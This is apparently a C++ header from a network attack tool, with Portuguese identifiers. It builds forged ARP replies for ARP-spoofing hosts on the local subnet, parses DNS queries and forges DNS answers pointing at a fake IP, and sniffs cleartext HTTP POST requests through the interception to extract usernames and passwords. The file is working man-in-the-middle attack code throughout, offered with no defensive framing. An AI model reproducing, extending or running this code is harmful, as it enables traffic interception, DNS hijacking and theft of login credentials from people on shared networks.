#pragma once
#include <stddef.h>
#include <stdint.h>
#include <string.h>
#include <stdio.h>
#include <strings.h>
#include <ctype.h>
#include "portal_parse.h"

namespace remitm {
struct HttpObs {
  char metodo[8] = "", host[64] = "", caminho[96] = "";
  bool login = false; char usuario[65] = "", senha[65] = "";
};
inline uint16_t rd16(const uint8_t *p) { return (uint16_t)((uint16_t)p[0] << 8 | p[1]); }
inline void wr16(uint8_t *p, uint16_t v) { p[0] = (uint8_t)(v >> 8); p[1] = (uint8_t)v; }
inline void wr32(uint8_t *p, const uint8_t v[4]) { memcpy(p, v, 4); }
inline bool dentroOrcamento(uint32_t inicio, uint32_t agora, uint32_t limite) { return (uint32_t)(agora - inicio) < limite; }

inline bool textoIp(const char *s, uint8_t ip[4]) {
  if (!s || !ip) return false;
  for (uint8_t i = 0; i < 4; i++) {
    if (!isdigit((unsigned char)*s)) return false;
    unsigned v = 0; uint8_t d = 0;
    while (isdigit((unsigned char)*s)) { v = v * 10 + (unsigned)(*s++ - '0'); if (++d > 3 || v > 255) return false; }
    ip[i] = (uint8_t)v;
    if (i < 3) { if (*s++ != '.') return false; }
  }
  return *s == 0;
}

inline bool ipUnicast(const uint8_t ip[4]) {
  return ip && memcmp(ip, "\0\0\0\0", 4) && memcmp(ip, "\xFF\xFF\xFF\xFF", 4) && ip[0] != 127 && ip[0] < 224;
}
inline bool aprendeMacPermitido(bool resolvendo, const uint8_t mac[6], const uint8_t nossoMac[6]) {
  return resolvendo && mac && nossoMac && !(mac[0] & 1) && memcmp(mac, nossoMac, 6);
}
inline bool mesmaSubrede(const uint8_t a[4], const uint8_t b[4], const uint8_t mask[4]) {
  for (uint8_t i = 0; i < 4; i++) if ((a[i] & mask[i]) != (b[i] & mask[i])) return false;
  return true;
}
inline bool alvoMitmValido(const uint8_t ip[4], const uint8_t local[4], const uint8_t gateway[4], const uint8_t mask[4]) {
  return ipUnicast(ip) && mesmaSubrede(ip, local, mask) && memcmp(ip, local, 4) && memcmp(ip, gateway, 4);
}
inline bool normalizaDominio(char *s) {
  if (!s || !*s) return false;
  size_t n = strlen(s); if (n > 253) return false;
  if (s[n - 1] == '.') s[--n] = 0;
  if (!n) return false; size_t label = 0;
  for (size_t i = 0; i < n; i++) {
    unsigned char &c = (unsigned char &)s[i];
    if (c == '.') { if (!label || s[i - 1] == '-') return false; label = 0; continue; }
    if (!(isalnum(c) || c == '-')) return false;
    c = (unsigned char)tolower(c); if (++label > 63 || (label == 1 && c == '-')) return false;
  }
  return label && s[n - 1] != '-';
}

inline size_t montaArp(uint8_t *out, size_t cap, const uint8_t dst[6], const uint8_t origemMac[6], const uint8_t origemIp[4], const uint8_t alvoMac[6], const uint8_t alvoIp[4], bool pedido = false) {
  if (!out || !dst || !origemMac || !origemIp || !alvoMac || !alvoIp || cap < 42) return 0;
  memset(out, 0, 42);
  static const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(out, pedido ? broadcast : dst, 6); memcpy(out + 6, origemMac, 6); wr16(out + 12, 0x0806);
  wr16(out + 14, 1); wr16(out + 16, 0x0800); out[18] = 6; out[19] = 4; wr16(out + 20, pedido ? 1 : 2);
  memcpy(out + 22, origemMac, 6); wr32(out + 28, origemIp);
  if (!pedido) memcpy(out + 32, alvoMac, 6); wr32(out + 38, alvoIp);
  return 42;
}
inline bool analisaArp(const uint8_t *f, size_t n, uint8_t mac[6], uint8_t ip[4]) {
  if (!f || n < 42 || rd16(f + 12) != 0x0806 || rd16(f + 14) != 1 || rd16(f + 16) != 0x0800 || f[18] != 6 || f[19] != 4 || rd16(f + 20) != 2) return false;
  if (mac) memcpy(mac, f + 22, 6); if (ip) wr32(ip, f + 28);
  return true;
}

struct Consulta {
  size_t ip = 0, udp = 0, dns = 0, fimPergunta = 0;
  uint16_t porta = 0, ipId = 0;
};
inline bool analisaConsulta(const uint8_t *f, size_t n, Consulta &c, char *nome = nullptr, size_t cap = 0) {
  c = {}; if (nome && cap) nome[0] = 0;
  if (!f || n < 14 + 20 + 8 + 17 || rd16(f + 12) != 0x0800 || (f[14] >> 4) != 4) return false;
  size_t ip = 14, ih = (size_t)(f[ip] & 15) * 4;
  if (ih < 20 || ip + ih + 8 > n || (rd16(f + ip + 6) & 0x3FFF) || f[ip + 9] != 17) return false;
  size_t total = rd16(f + ip + 2); if (total < ih + 8 + 17 || ip + total > n) return false;
  size_t udp = ip + ih, ul = rd16(f + udp + 4), dns = udp + 8;
  if (ul < 25 || ul > total - ih || rd16(f + udp + 2) != 53 || dns + ul - 8 > n) return false;
  const uint8_t *d = f + dns; size_t dn = ul - 8;
  if (rd16(d + 2) & 0x8000 || (rd16(d + 2) & 0x7800) || rd16(d + 4) != 1) return false;
  size_t p = 12; char local[254]; size_t nl = 0;
  while (p < dn) {
    uint8_t l = d[p++];
    if (!l) break;
    if (l > 63 || p + l > dn || nl + l + 1 >= sizeof local) return false;
    for (uint8_t i = 0; i < l; i++) {
      unsigned char ch = d[p + i]; if (!(isalnum(ch) || ch == '-')) return false;
      local[nl++] = (char)tolower(ch);
    }
    local[nl++] = '.'; p += l;
  }
  if (!p || d[p - 1] != 0 || p + 4 > dn || rd16(d + p) != 1 || rd16(d + p + 2) != 1) return false;
  if (nl) local[nl - 1] = 0; else return false;
  if (nome) { if (cap <= nl - 1) return false; memcpy(nome, local, nl); }
  c.ip = ip; c.udp = udp; c.dns = dns; c.fimPergunta = dns + p + 4; c.porta = rd16(f + udp); c.ipId = rd16(f + ip + 4);
  return true;
}

inline uint16_t checksumIp(const uint8_t *ip, size_t n) {
  uint32_t s = 0; for (size_t i = 0; i + 1 < n; i += 2) s += rd16(ip + i);
  while (s >> 16) s = (s & 0xFFFF) + (s >> 16);
  return (uint16_t)~s;
}
inline void reescreveEthernet(uint8_t *f, size_t n, const uint8_t dst[6], const uint8_t src[6]) {
  if (!f || n < 14) return; memcpy(f, dst, 6); memcpy(f + 6, src, 6);
}

inline size_t respostaDnsA(uint8_t *out, size_t cap, const uint8_t *req, size_t n, const Consulta &c, const uint8_t ipFalso[4], const uint8_t macAlvo[6], const uint8_t macNosso[6]) {
  if (!out || !req || !ipFalso || c.fimPergunta <= c.dns + 16) return 0;
  size_t pergunta = c.fimPergunta - c.dns, dn = pergunta + 16, totalIp = 20 + 8 + dn, total = 14 + totalIp;
  if (cap < total || totalIp > 0xFFFF || c.ip + 20 > n || c.udp + 8 > n || c.fimPergunta > n) return 0;
  memset(out, 0, total);
  memcpy(out, macAlvo, 6); memcpy(out + 6, macNosso, 6); wr16(out + 12, 0x0800);
  uint8_t *ip = out + 14; ip[0] = 0x45; wr16(ip + 2, (uint16_t)totalIp); wr16(ip + 4, c.ipId); ip[8] = 64; ip[9] = 17;
  memcpy(ip + 12, req + c.ip + 16, 4); memcpy(ip + 16, req + c.ip + 12, 4); wr16(ip + 10, checksumIp(ip, 20));
  uint8_t *udp = ip + 20; wr16(udp, 53); wr16(udp + 2, c.porta); wr16(udp + 4, (uint16_t)(8 + dn));
  uint8_t *dns = udp + 8; memcpy(dns, req + c.dns, pergunta);
  wr16(dns + 2, 0x8180); wr16(dns + 4, 1); wr16(dns + 6, 1); wr16(dns + 8, 0); wr16(dns + 10, 0);
  uint8_t *a = dns + pergunta; wr16(a, 0xC00C); wr16(a + 2, 1); wr16(a + 4, 1); wr16(a + 6, 0); wr16(a + 8, 60); wr16(a + 10, 4); memcpy(a + 12, ipFalso, 4);
  return total;
}

// Observa requisicoes HTTP em texto claro (TCP destino 80) que passam pelo MITM.
// Nao trata fragmentacao/reassembly: apenas o primeiro segmento de cada requisicao.
inline bool analisaHttp(const uint8_t *f, size_t n, HttpObs &o) {
  o = {};
  if (!f || n < 14 + 20 + 20 || rd16(f + 12) != 0x0800 || (f[14] >> 4) != 4) return false;
  size_t ip = 14, ih = (size_t)(f[ip] & 15) * 4;
  if (ih < 20 || ip + ih + 20 > n || f[ip + 9] != 6) return false;
  uint16_t frag = rd16(f + ip + 6);
  if (frag & 0x3FFF) return false;                         // fragmento ou MF
  size_t total = rd16(f + ip + 2);
  if (total < ih + 20 || ip + total > n) return false;
  size_t tcp = ip + ih, th = (size_t)(f[tcp + 12] >> 4) * 4;
  if (th < 20 || tcp + th > ip + total) return false;
  if (rd16(f + tcp + 2) != 80) return false;               // somente requisicoes para porta 80
  const uint8_t *pay = f + tcp + th; size_t pl = ip + total - tcp - th;
  if (pl < 14) return false;
  char buf[512]; size_t bl = pl < sizeof buf - 1 ? pl : sizeof buf - 1;
  memcpy(buf, pay, bl); buf[bl] = 0;
  const char *fim = strstr(buf, "\r\n\r\n"); if (!fim) return false;
  size_t hdr = (size_t)(fim - buf);
  const char *sp = buf; size_t ml = 0;
  while (sp < buf + hdr && *sp != ' ' && ml < sizeof o.metodo - 1) { char c = *sp++; if (c < 'A' || c > 'Z') return false; o.metodo[ml++] = c; }
  if (sp >= buf + hdr || *sp != ' ') return false; sp++;
  const char *pe = sp; while (pe < buf + hdr && *pe != ' ' && *pe != '\r') pe++;
  size_t plen = (size_t)(pe - sp); if (!plen || plen >= sizeof o.caminho) return false;
  for (size_t i = 0; i < plen; i++) { if (sp[i] < 0x20 || sp[i] > 0x7E) return false; o.caminho[i] = sp[i]; }
  // Host (case-insensitive)
  const char *linha = strstr(buf, "\r\n");
  while (linha && linha < fim) {
    linha += 2;
    if (linha + 5 <= fim && !strncasecmp(linha, "Host:", 5)) {
      const char *v = linha + 5; while (v < fim && (*v == ' ' || *v == '\t')) v++;
      const char *e = v; while (e < fim && *e != '\r' && e < v + (long)sizeof o.host - 1) e++;
      size_t hl = (size_t)(e - v); if (!hl) return false;
      for (size_t i = 0; i < hl; i++) { if (v[i] <= 0x20 || v[i] > 0x7E) return false; o.host[i] = v[i]; }
      break;
    }
    linha = strstr(linha, "\r\n");
  }
  if (!o.host[0]) return false;
  if (!strcmp(o.metodo, "POST")) {
    const char *corpo = fim + 4;
    char senha[80] = {};
    bool ok = campoDoCorpo(corpo, "password", senha, sizeof senha) || campoDoCorpo(corpo, "pass", senha, sizeof senha) ||
              campoDoCorpo(corpo, "passwd", senha, sizeof senha) || campoDoCorpo(corpo, "p", senha, sizeof senha);
    if (ok && senhaValida(senha)) {
      char bruto[80] = {};
      static const char *camposU[] = {"u", "email", "username", "user", "login"};
      for (const char *campo : camposU) if (campoDoCorpo(corpo, campo, bruto, sizeof bruto)) break;
      size_t ju = 0;
      for (const unsigned char *q = (const unsigned char *)bruto; *q && ju + 1 < sizeof o.usuario; q++) if (*q >= 0x20 && *q != 0x7F) o.usuario[ju++] = (char)*q;
      snprintf(o.senha, sizeof o.senha, "%s", senha);
      o.login = true;
    }
  }
  return true;
}
}
